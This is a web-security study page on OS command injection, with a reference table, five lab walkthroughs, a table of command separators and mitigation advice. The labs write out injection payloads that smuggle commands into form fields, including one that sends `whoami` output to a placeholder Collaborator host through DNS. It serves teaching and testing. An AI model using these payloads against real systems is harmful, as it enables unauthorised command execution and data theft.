[Home](../README.md) / [Web security](README.md) / Injection

# OS command injection

| Reference | Details |
|---|---|
| **Summary** | User input is passed to an operating system command and executed on the server. |
| **Impact** | Command execution on the server and possible full compromise. |
| **Typical severity** | Critical |
| **CWE** | [CWE-78](https://cwe.mitre.org/data/definitions/78.html) |
| **OWASP Top 10 (2025)** | A05 Injection |
| **Where to test** | Network tools, file conversion, email functions, report generation |
| **Tools** | Burp Suite, Collaborator, Commix |
| **Remediation** | Avoid system commands. If one is required, accept only fixed, allowlisted values. |
| **Practice** | 5 step-by-step labs |

**On this page:** [Description](#description) · [Impact](#impact) · [Labs](#labs) · [Command separators](#command-separators) · [Mitigation](#mitigation)

## Description

The app passes user input to the operating system without proper checks. An attacker can then run commands and may take over the application and its data.

## Impact

- Command execution on the server.
- Disclosure or modification of all application data.
- Lateral movement to other internal systems.
- Installation of malware.

## Labs

Select a lab to open its steps.

<details>
<summary><b>Lab 1: Simple command injection</b></summary>

**Goal:** Find out which user the server runs as.

**Method:** The `|` separator executes a second command.

**Steps**

1. Open a product, click **Check stock** and send the request to Repeater.
2. Find `storeId` and change it to:

```text
storeId=1|whoami
```

3. The reply contains the user name.

</details>

<details>
<summary><b>Lab 2: Blind injection with a time delay</b></summary>

**Goal:** Prove that a command ran when nothing is shown.

**Method:** `ping` with a fixed count takes a predictable time, so a delay confirms execution.

**Steps**

1. Send the **Submit feedback** request to Repeater.
2. Test each field: name, email, subject and message. Here, `email` is the weak one.
3. Use:

```text
email=x||ping+-c+10+127.0.0.1||
```

4. The reply takes about 10 seconds.

</details>

<details>
<summary><b>Lab 3: Blind injection with output redirection</b></summary>

**Goal:** Read the result of `whoami`.

**Method:** The command output is redirected to a file in a web-accessible folder.

**Steps**

1. Change `email` in the feedback request:

```text
email=||whoami>/var/www/images/output.txt||
```

2. Open any product image and send its request to Repeater.
3. Change the file name to `output.txt`:

```text
GET /image?filename=output.txt
```

4. The reply contains the user name.

</details>

<details>
<summary><b>Lab 4: Blind injection with an external server</b></summary>

**Goal:** Make the server contact you.

**Method:** `nslookup` resolves a Collaborator domain, which records the interaction.

**Steps**

1. Change `email`:

```text
email=x||nslookup+x.YOUR-COLLABORATOR||
```

2. Open **Collaborator** and poll. A DNS lookup proves that the command ran.

</details>

<details>
<summary><b>Lab 5: Blind injection with data theft</b></summary>

**Goal:** Receive the output of a command.

**Method:** Backticks execute a command and insert its output into the domain name.

**Steps**

1. Change `email`:

```text
email=||nslookup+`whoami`.YOUR-COLLABORATOR||
```

2. Poll **Collaborator**. The user name is the first part of the domain name.
3. Submit it.

</details>

## Command separators

| Works on | Separators |
|---|---|
| Windows and Unix | `&`, `&&`, `\|`, `\|\|` |
| Unix only | `;` and a new line (`0x0a` or `\n`) |

On Unix, a command can also run inside another one:

```text
`command`
$(command)
```

## Mitigation

The best fix is not to call operating system commands from application code. If you have to:

- Allow only values from a fixed list.
- Check that a number is really a number.
- Allow only letters and digits, with no spaces or symbols.

---

Previous: [NoSQL injection](10-nosql-injection.md) | Next: [XML injection and XXE](12-xml-injection-xxe.md)
